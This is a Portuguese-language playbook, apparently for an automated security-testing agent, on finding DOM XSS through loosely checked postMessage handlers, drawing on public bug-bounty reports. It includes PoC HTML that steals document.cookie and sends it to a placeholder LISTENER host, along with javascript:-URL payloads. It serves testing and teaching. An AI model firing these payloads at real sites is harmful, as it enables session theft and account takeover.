---
title: XSS — DOM XSS via postMessage
tags: [xss, dom, postmessage, origin, eval, innerhtml, iframe, opener]
upstream: hexbrainai.com (HackerOne #603764 Upserve, #398054 HackerOne/Marketo, #374919 HackerOne/Drift, #422043 Shopify)
---

# XSS — DOM XSS via `postMessage`

> O bug raramente é "falta checar origem". É uma checagem **frouxa**
> (`indexOf`, `includes`, `startsWith`, `endsWith`, `null`, `opener`) ou um sink
> perigoso (`eval`, `innerHTML`, `location`) alimentado por `event.data`.

## Quando usar

- A aplicação usa `postMessage`/`addEventListener("message")` (widgets, iframes,
  apps embarcadas, SDKs de terceiros).
- Há integração com Marketo, Drift, Wistia, Shopify Embedded SDK, chat widgets.
- Você encontrou um handler que aceita dados e não sabe se valida a origem.

## 1. Achar os handlers

```bash
# no JS do alvo (e de terceiros carregados por ele)
grep -REn "addEventListener\(\s*[\"']message|\.on\(\s*[\"']message|onmessage\s*=" js/
grep -REn "postMessage" js/
```

Extraia a função e responda: valida `event.origin`? valida `event.source`? para
onde vai `event.data`?

## 2. Checagens de origem quebradas

### 2.1. `indexOf`/`includes`/`startsWith` sem âncora

```js
if (~e.origin.indexOf("https://hq.upserve.com")) { eval(e.data["exec"]); }
```

Um atacante registra `https://hq.upserve.com.mydomain.com` e passa. Payload:

```html
<iframe src="https://inventory.upserve.com/login/"></iframe>
<script>
  document.querySelector('iframe').contentWindow.postMessage(
    {exec: "fetch('//LISTENER/?c='+document.cookie)"}, "*");
</script>
```

### 2.2. `e.source === window.opener` sem validar origem

Se o handler aceita mensagens quando `e.source === window.opener`, abra a página
com `window.open()` do seu site e poste mensagens:

```js
const w = window.open("https://www.hackerone.com/");
setInterval(() => w.postMessage({...}, "*"), 250);
```

### 2.3. Origem `null`

Páginas em `data:`, `srcdoc` ou sandbox têm `origin === "null"`. Se o código
aceita `null` (ou usa `*`), qualquer iframe controlado passa.

## 3. Sinks perigosos no handler

Depois da checagem, procure o sink:

| Sink | Payload no `data` |
|---|---|
| `eval(e.data.exec)` | `{exec:"alert(93471)"}` |
| `element.innerHTML = e.data.html` | `{html:"<img src=x onerror=alert(93471)>"}` |
| `location.href = e.data.url` | `{url:"javascript:alert(93471)"}` |
| `document.write(...)` | HTML cru |
| `$(...).append(html)` | HTML cru |
| `element.setAttribute(k, v)` | `src`/`href`/`on*` |

### 3.1. `location.href` com `javascript:` (Marketo/HackerOne)

O handler lia `mktoResponse.data.followUpUrl` e fazia `location.href = u`:

```json
{"mktoResponse":{"for":"mktoFormMessage0","error":false,
 "data":{"formId":"1013","followUpUrl":"javascript:alert(93471);//"}}}
```

CSP bloqueia redirecionar para `javascript:` (equivale a inline); em navegador
sem CSP (ou com bypass) executa. Mesmo sem bypass, `https://attacker` ainda
permite phishing.

### 3.2. `setWindowLocation` (Shopify Embedded SDK)

```js
$$$('iframe')[0].contentWindow.postMessage(
  '{"message":"Shopify.API.setWindowLocation","data":"javascript:alert(93471);0[0]"}', '*');
```

Sozinho é self-XSS (a app está autenticada como você). Encadeie com cookie
stuffing + login CSRF (`xss-cookies-refletidos`) para atingir a sessão da vítima.

## 4. PoC genérico

```html
<iframe id=f src="https://ALVO/endpoint-vulneravel"></iframe>
<script>
  const f = document.getElementById('f');
  f.onload = () => f.contentWindow.postMessage(
    {exec: "document.location='https://LISTENER/?c='+document.cookie"}, "*");
</script>
```

Sirva via **HTTPS** (evita mixed-content) e abra com popup permitido quando
necessário.

## 5. Limitação do agente (importante)

O agente **não tem navegador**: ele identifica o handler, a checagem frouxa e o
sink por leitura de código, mas **não executa** o `postMessage`. Portanto:

- Achado confirmado = handler vulnerável + sink + payload compatível.
- Execução no navegador é verificação do operador; sem browser, registre como
  hipótese `medium` com o trecho de código e a limitação.

## Evidência mínima (`record_finding`)

- `evidence`: trecho do handler com a checagem de origem e o sink.
- `control_evidence`: a origem legítima esperada, mostrando por que a checagem
  frouxa aceita uma origem diferente.
- `impact`: qual ação o sink permite (exec JS, redirect, credential capture).

## Cobertura (`record_coverage`)

- `handlers-message` — quantos handlers encontrados?
- `origin-check` — exata / frouxa / `null` / `opener`?
- `sink` — qual sink e payload?
- `execucao` — confirmada ou hipótese (sem browser)?

## Falsos positivos e kill signals

- Handler valida `event.origin === "https://app.alvo.com"` (exato) → sem bypass
  por origem; só explore se houver outro defeito (sink perigoso na origem
  legítima, o que exige XSS prévio).
- `postMessage(..., "*")` no **envio** não é vulnerabilidade por si; o problema
  é o **receptor**.
- Sink recebe dado mas valida com allowlist antes de usar.
- Código de terceiro carregado mas handler não instalado na página alvo.

## Orçamento e parada

- Priorize widgets/SDKs conhecidos (Marketo, Drift, Shopify) — handlers globais.
- Um handler vulnerável + sink basta; não fuzz dezenas de mensagens sem browser.
- Se a checagem é exata e não há sink, pare e registre.
